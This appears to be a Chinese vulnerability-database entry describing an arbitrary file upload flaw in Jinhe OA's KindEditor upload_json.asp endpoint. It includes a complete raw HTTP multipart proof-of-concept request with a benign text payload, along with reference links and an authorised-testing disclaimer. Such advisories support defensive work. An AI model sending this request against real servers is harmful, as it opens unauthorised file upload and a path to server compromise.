---
title: 金和OA /c6/KindEditor1/asp/upload_json.asp 任意文件上传漏洞
cve: ''
severity: 严重
type: 文件上传
vendor: 金和
product: 金和OA
published: '2024-01-15'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/9d4aa02e-fee8-4f95-9a8a-16a04869b45c
biupoc_url: https://poc.biu.life/ti/s8r3xhSy5HGH4v5FxELJ6_Dj4Rgkc3aNwrzT4ycwBUTJa-zVkFBb5Ix2zBKUdFWnwpcBeqRzt80_SW8RyFfNXGM0VjrZROzsBbNMBxpxl5NBgUO8bnCz4vFA6kWDew
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%87%91%E5%92%8COA/%E9%87%91%E5%92%8COA_upload_json.asp%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_36618918/article/details/135480731
- https://cn-sec.com/archives/2667375.html
- https://www.cnblogs.com/iAmSoScArEd/p/10575936.html
- https://cloud.tencent.com/developer/article/2096447
---

# 金和OA /c6/KindEditor1/asp/upload_json.asp 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/s8r3xhSy5HGH4v5FxELJ6_Dj4Rgkc3aNwrzT4ycwBUTJa-zVkFBb5Ix2zBKUdFWnwpcBeqRzt80_SW8RyFfNXGM0VjrZROzsBbNMBxpxl5NBgUO8bnCz4vFA6kWDew) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：金和OA
- **收录日期**：2024-01-15
- **PoC 状态**：Public

## 描述

金和OA /c6/KindEditor1/asp/upload_json.asp?dir=file 存在任意文件上传漏洞

## PoC

```http
POST /c6/KindEditor1/asp/upload_json.asp?dir=file HTTP/1.1
Host: 
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 336
Content-Type: multipart/form-data; boundary=---------------------------153857212076213662067051609723
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_12_6) AppleWebKit/604.5.6 (KHTML, like Gecko) Version/11.0.3 Safari/604.5.6

-----------------------------153857212076213662067051609723
Content-Disposition: form-data; name="localUrl"


-----------------------------153857212076213662067051609723
Content-Disposition: form-data; name="imgFile"; filename="hhh.txt"
Content-Type: image/png

hhh
-----------------------------153857212076213662067051609723--
```

独立文件：[`pocs/2024/2024_金和oa-c6-kindeditor1-asp-upload-json-asp-任意文件上传漏洞.http`](../../pocs/2024/2024_金和oa-c6-kindeditor1-asp-upload-json-asp-任意文件上传漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/9d4aa02e-fee8-4f95-9a8a-16a04869b45c
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%87%91%E5%92%8COA/%E9%87%91%E5%92%8COA_upload_json.asp%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_36618918/article/details/135480731
- https://cn-sec.com/archives/2667375.html
- https://www.cnblogs.com/iAmSoScArEd/p/10575936.html
- https://cloud.tencent.com/developer/article/2096447
